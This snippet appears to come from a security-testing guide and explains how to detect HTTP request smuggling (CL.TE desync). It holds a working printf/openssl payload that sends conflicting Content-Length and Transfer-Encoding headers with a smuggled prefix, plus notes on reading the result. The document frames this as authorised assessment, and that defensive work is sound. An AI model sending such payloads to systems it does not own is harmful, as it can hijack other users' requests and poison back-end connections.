**A desync shows up as timing on a kept-alive connection, not as a payload visible in a single response.**

```bash
# both framing headers on one persistent connection, then a normal request
printf 'POST / HTTP/1.1\r\nHost: target\r\nContent-Length: 6\r\nTransfer-Encoding: chunked\r\nConnection: keep-alive\r\n\r\n0\r\n\r\nG' \
  | timeout 10 openssl s_client -quiet -connect target:443 -servername target 2>/dev/null | head -20
```

Confirmed when the connection yields two responses for one request, or the follow-up response never arrives before the timeout — the back-end consumed the tail of the body as the start of the next request.

Failure looks like a clean `400` for the ambiguous request: that layer rejects double framing, which is the intended fix. Test only hosts you own or are authorised to assess, and expect the result to differ between the HTTP/1.1 and HTTP/2 front-ends.
